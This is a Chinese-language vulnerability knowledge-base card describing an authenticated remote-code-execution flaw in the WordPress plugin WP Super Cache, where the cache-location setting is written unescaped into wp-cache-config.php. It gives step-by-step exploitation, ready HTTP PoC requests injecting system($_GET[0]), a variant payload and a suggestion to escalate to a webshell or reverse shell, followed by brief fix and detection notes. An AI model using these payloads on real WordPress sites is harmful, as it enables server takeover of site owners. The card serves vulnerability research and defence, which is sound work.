---
id: web-php-rce-wp-super-cache-cache-path-config-injection
title: WP Super Cache 后台缓存路径未转义写入 wp-cache-config.php 导致 RCE（2021 年 1.7.1 认证漏洞）
type: scenario
domain: web
path: web/php/rce
technique: wordpress-plugin-config-file-write-injection
tags:
- php
- wordpress
- plugin
- wp-super-cache
- config-write
- rce
- authenticated
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
affected_versions: WP Super Cache 1.7.1（原文标记；实测 1.4.8 亦复现；v1.7.4 修复）
verification:
  verified_by: verifier-V890
  verified_at: '2026-11-17T05:06:56+08:00'
  notes: 已对照原文与 25 张图核对：源码链 wp-cache.php ['action']==='scupdates' + ['wp_cache_location'] → realpath(trailingslashit(dirname())) →  → trailingslashit+wpsc_deep_replace(array('..','\'),basename) →  → rename → wp_cache_replace_line 的 preg_match+fputs 无转义写入 wp-cache-config.php（图02/03），第31行 $cache_path 成功写入 ';\system($_GET[0]);#（图06/17），设置页 URL 追加 &0=whoami 执行（图15 可见 system() 调用痕迹）均与卡一致；源图 19 确认 v1.7.4 修复为 preg_replace('/[<>"'\r\n\t()$\[\];#]/','',$new_cache_path)+var_export，卡的修复描述准确。affected_versions 已按原文核对：1.7.1 为 2021-03 公开漏洞版本标记、实测环境 1.4.8、v1.7.4 修复，原文均明确，保留现有字段不再改动；cve 原文未提故留空。PoC 中 submit=更新 为原文未展示的表单字段（服务端只校验 action/wp_cache_location，不影响利用），未验证点：未本机复跑；frontmatter 无 sources/source_url。dedup 候选均为其它 WordPress 插件漏洞（上传/LFI/SQLi），非同链，判重成立。
url: /docs/web/php/rce/web-php-rce-wp-super-cache-cache-path-config-injection/
draft: false
kb_aliases:
- WP Super Cache RCE
- wp-cache-config.php 写入 getshell
- wp_cache_location 注入
- WordPress 插件缓存路径 getshell
- wp_cache_replace_line 代码注入
---

## 一句话结论

已登录 WordPress 后台的管理员在 WP Super Cache 设置页把「缓存位置」填成 `.../cache/';system($_GET[0]);#`，插件更新配置时调用 `wp_cache_replace_line` 把用户值原样拼进 `$cache_path = '<值>';` 写入 `wp-cache-config.php`，单引号闭合后注入 PHP 代码；之后访问加载该配置的设置页并在 URL 带 `0=<命令>` 即执行。v1.7.4 通过正则剔除特殊字符并改 `var_export` 修复。

## 原理

- `wp-cache.php` 处理 `POST wp_cache_location`：`$dir = realpath(trailingslashit(dirname($_POST['wp_cache_location'])))`；失败则回落默认 `WP_CONTENT_DIR . '/cache/'`。成功时 `$dir = trailingslashit($dir) . wpsc_deep_replace(array('..','\\'), basename($_POST['wp_cache_location']))`，再 `$new_cache_path = $dir`。
- 若新路径与当前 `$cache_path` 不同，执行 `rename()` 后调用：
  `wp_cache_replace_line('^ *\$cache_path', "\$cache_path = '" . $cache_path . "';", $wp_cache_config_file)`
- `wp_cache_replace_line` 用 `preg_match("/$old/", $line)` 找到配置行后直接 `fputs($fd, $new . '//Added by WP-Cache Manager\n')`，没有任何转义/白名单，用户可控字符串即进入 PHP 配置文件。
- 注入串用单引号闭合左引号，用 `#` 注释掉模板尾部的 `';`（用 `//` 会被 `basename()` 等路径处理吃掉，故用 `#`）。
- 由于路径先经 `dirname()/realpath()`，payload 中若再出现单引号（如 `$_GET['x']`），被转义反斜杠影响后 `dirname()` 会把引号后的部分当文件名截掉、`realpath()` 返回 false，导致回落到默认路径而不写入；因此用 `$_GET[0]` 形式避免内层引号。注入后的基础目录必须真实存在（默认 `/cache/` 或事先让插件创建过的目录），否则 `$new_cache_path` 不生效。
- 配置文件 `wp-cache-config.php` 被插件各页面 `include`，其中被写入的 `system(...)` 随包含执行；URL 参数 `0` 提供命令。

## 触发条件

- 攻击者已取得 WordPress 管理员会话（该漏洞为认证后 RCE）。
- 目标安装受影响版本的 WP Super Cache，`wp-content` 可写、`wp-cache-config.php` 可写。
- 缓存路径的基础目录存在（默认 `wp-content/cache/`，或先提交一个正常路径让插件创建）。

## 利用步骤

1. 登录 WordPress 后台，进入 `wp-admin/options-general.php?page=wpsupercache&tab=settings`。
2. 在「缓存位置」填入 `d:\站点路径/wp-content/cache/';system($_GET[0]);#`（Linux 用绝对路径同理），提交更新。
3. 确认 `wp-content/wp-cache-config.php` 中出现 `$cache_path = '...';system($_GET[0]);#...`。
4. 访问设置页并在 URL 追加 `&0=whoami`，页面（或错误输出）回显命令结果。
5. 需要持久化时替换为写 webshell/反弹 shell 的命令。

## PoC

```http
POST /wp-admin/options-general.php?page=wpsupercache&tab=settings HTTP/1.1
Host: target
Cookie: wordpress_logged_in_...=<管理员会话>
Content-Type: application/x-www-form-urlencoded

action=scupdates&wp_cache_location=<WP路径>/wp-content/cache/';system($_GET[0]);#&submit=更新
```

```http
GET /wp-admin/options-general.php?page=wpsupercache&tab=settings&0=whoami HTTP/1.1
Host: target
Cookie: wordpress_logged_in_...=<管理员会话>
```

配置文件写入结果：

```php
$cache_path = '/var/www/html/wp-content/cache/';system($_GET[0]);#...
```

变体 payload（告警较多但可用）：`/cache/';system($_GET[0]);?><!--`。

## 变体与关联

- 修复版 1.7.4 对 `$new_cache_path` 做 `preg_replace('/[<>"\'\r\n\t()\$\[\];#]/', '', ...)` 并改用 `var_export` 写入，特殊字符被剔除后注入失效。
- 同类「后台配置项写入 PHP 配置文件 getshell」：[[web-php-rce-phpyun-backend-config-index-fwrite-webshell]]、[[web-php-rce-seacms-admin-config-mark-quote-escape-inversion-php-write]]、[[web-php-rce-tuzicms-do-fenye-config-write-rce]]、[[web-php-discuz-utility-convert-saveconfig-key-injection-webshell]]。
- 该文件格式一旦被破坏（如引号未正确闭合）WordPress 会报 parse error，目标站点可能白屏，属于副作用风险。

## 检测与防御

- 升级 WP Super Cache 到 1.7.4+（或最新版），限制后台管理员数量并启用强口令/两步验证。
- 配置写入统一使用 `var_export`/常量定义或独立数据文件，禁止把用户输入拼接进 PHP 源码。
- 文件完整性监控 `wp-cache-config.php`，比对 `$cache_path` 行是否出现在预期外的函数调用；监控后台设置请求中缓存路径字段包含 `'`、`#`、`system`、`$_GET` 等特征。
- WAF 对后台请求的 `wp_cache_location` 做字符白名单（仅路径字符）。
